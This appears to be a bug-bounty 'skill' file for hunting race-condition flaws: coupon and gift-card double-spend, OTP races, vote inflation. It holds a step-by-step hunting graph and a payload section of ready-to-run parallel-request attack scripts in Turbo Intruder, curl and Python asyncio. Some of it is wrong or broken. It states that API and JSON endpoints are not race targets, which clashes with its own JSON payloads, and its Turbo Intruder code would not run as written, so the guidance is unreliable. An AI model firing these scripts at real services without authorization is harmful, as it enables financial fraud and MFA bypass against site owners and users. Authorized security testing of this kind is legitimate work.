---
name: hunt-race-condition
description: "Hunting skill for race condition vulnerabilities. Covers coupon double-redemption, gift-card double-spend, MFA-OTP race, account-create race, token double-mint, vote inflation, password-reset race, rate-limit bypass. Uses single-packet HTTP/2 attacks and synchronized parallel requests."
sources: github, hackerone_public, portswigger_research, flatt_security
report_count: 10
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "Endpoints enforcing one-per-user or limited-quantity constraints (/vote, /redeem, /apply-coupon, /purchase, /checkout, /transfer, /invite, /upgrade, /delete)"
  - "Missing atomic operations (read-then-write without DB locking, missing SELECT...FOR UPDATE, optimistic UI updates)"
  - "JavaScript single-use buttons disabled client-side without server lock"
  - "Response headers X-RateLimit-* without atomic enforcement"
requires:
  - "Target serves stateful HTML endpoints with authenticated actions"
  - "Ability to send concurrent requests (HTTP/2 preferred)"
skip_if:
  - "Target is API-only (JSON responses are not race targets)"
  - "All sensitive endpoints implement row-level locks or atomic transactions"
related_skills:
  hunt-business-logic: "Race conditions are concurrency arm of business logic state machines"
  hunt-mfa-bypass: "OTP/validate race bypasses MFA lockout"
  hunt-ato: "Account creation/email race enables takeover"
  hunt-api-misconfig: "Wallet/balance endpoints without atomic update are double-spend candidates"

## GRAPH

### 1. PROBE_ENDPOINTS
type: probe
action: "Identify endpoints with one-per-user or limited-quantity constraints"
run: |
  grep -rE "(vote|upvote|like|redeem|apply-coupon|purchase|checkout|transfer|invite|upgrade|delete)" --include="*.js" src/
  # Map endpoints enforcing constraints
pass: "Candidate endpoints found" → 2. DETECT_ATOMICITY
fail: "No candidate endpoints" → 5. NOT_VULNERABLE
note: "Enumerate every endpoint that enforces a "once per user" or "limited quantity" rule"

### 2. DETECT_ATOMICITY
type: detect
action: "Check for non-atomic operations in code or responses"
run: |
  # Ruby on Rails without lock
  grep -rn "find_by\|where.*first" --include="*.rb" | grep -v "lock"
  # PHP without FOR UPDATE
  grep -rn "SELECT.*WHERE" --include="*.php" | grep -v "FOR UPDATE"
  # Check headers for atomic enforcement absence
  curl -sI "https://$TARGET/$ENDPOINT" | grep -i "x-ratelimit"
pass: "Non-atomic patterns detected" → 3. BUILD_POC
fail: "Atomic protections present" → 5. NOT_VULNERABLE
note: "Missing SELECT...FOR UPDATE or lock calls indicates race window"

### 3. BUILD_POC
type: probe
action: "Create race payload using single-packet HTTP/2"
run: |
  cat > /tmp/race_payload.json << 'EOF'
  {"method":"POST","url":"https://$TARGET/$ENDPOINT","headers":{"Cookie":"$SESSION_COOKIE"}}
  EOF
  # Turbo Intruder single-packet script
  python3 - << 'PY'
  from turbo_intruder import RequestEngine, Engine
  engine = RequestEngine(endpoint='$TARGET/$ENDPOINT', engine=Engine.BURP2)
  for i in range(20):
      engine.queue({"method":"POST","url":"https://$TARGET/$ENDPOINT"})
  engine.openGate('race')
  PY
pass: "PoC ready" → 4. EXECUTE_RACE
fail: "PoC creation failed" → 5. NOT_VULNERABLE
note: "Use HTTP/2 single-packet for tight race window; verify target supports h2 via curl -sI --http2"

### 4. EXECUTE_RACE
type: probe
action: "Run race with authenticated session"
run: |
  # Execute prepared payload
  ./run_race.sh --cookie "$SESSION_COOKIE" --endpoint "$ENDPOINT"
  # Capture responses
  grep -i "200" race_results.log
pass: "≥ 2 successes where only 1 should succeed" → 6. WRITE_FINDING
fail: "No duplicate successes" → 5. NOT_VULNERABLE
note: "Verify actual state change (coupon used twice, vote counted twice)"

### 5. NOT_VULNERABLE
type: report
severity: none
action: "Record non-issue and move on."

### 6. WRITE_FINDING
type: report
severity: Medium
title: "Race condition — duplicate action on $ENDPOINT"
evidence:
  - "screenshot of duplicate 200 responses"
  - "log showing ≥ 2 successes for same one-time action"
  - "description of state change (coupon redeemed twice, balance doubled)"
note: "High severity for monetary/credit actions; Medium for reputation/limits; Low for read-only"

## PAYLOADS

### Turbo Intruder single-packet race
```python
# turbo_race.py
from turbo_intruder import RequestEngine, Engine
engine = RequestEngine(endpoint='$TARGET/$ENDPOINT', engine=Engine.BURP2)
for i in range(20):
    engine.queue({"method":"POST","url":"https://$TARGET/$ENDPOINT"})
engine.openGate('race')
```

### curl parallel race
```bash
for i in $(seq 1 15); do
  curl -s -o /dev/null -w "%{http_code}\n" \
    -X POST "https://$TARGET/$ENDPOINT" \
    -H "Cookie: $SESSION_COOKIE" \
    -H "Content-Type: application/json" &
  done
wait
```

### Python asyncio race
```python
import asyncio, aiohttp
async def race_request(session, url, payload):
    async with session.post(url, json=payload) as r:
        return await r.text()
async def main():
    url = "https://$TARGET/$ENDPOINT"
    payload = {"action":"use"}
    async with aiohttp.ClientSession(headers={"Cookie":"$SESSION_COOKIE"}) as session:
        tasks = [race_request(session, url, payload) for _ in range(20)]
        results = await asyncio.gather(*tasks)
    for r in results:
        print(r[:100])
asyncio.run(main())
```

## VALIDATION

Before reporting, confirm ALL three:
1. The same one-time action succeeded multiple times in a controlled test (screenshots/logs required)
2. There is measurable harm: financial loss, reputation manipulation, or quota bypass (duplicate counts have real-world impact)
3. The exploit reproduces reliably (≥ 80% success over 5 independent attempts within 10 minutes)

False positives:
- Public read-only pages lacking protection = Low/Info (no sensitive action)
- APIs and non-HTML endpoints = not race targets
- Header-absence alone without exploitability = not a finding
- Single success in race test = false positive (need ≥ 2 duplicate successes)

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| Race on coupon redemption | hunt-business-logic | Direct financial loss via double-spend |
| Race on OTP validation window | hunt-mfa-bypass | Bypass MFA lockout with concurrent verifications |
| Race on account creation/email swap | hunt-ato | Account takeover via email verification race |
| Race on wallet/balance deduction | hunt-api-misconfig | Double-spend balance or withdraw excess funds |
| Race on vote/upvote endpoint | hunt-business-logic | Manipulate reputation scores or trending algorithms |

## REFERENCES
- Kettle DEF CON 31 "Smashing the State Machine" (GitLab CVE-2022-4037)
- Flatt Security "First Sequence Sync" (10,000-req single-packet expansion)
- PortSwigger Research on race conditions and HTTP/2 attacks
- HackerOne public reports: coupon double-redemption, gift-card double-spend, MFA-OTP race cases
- nopCommerce CVE-2024-58248 (gift-card double-redemption)
---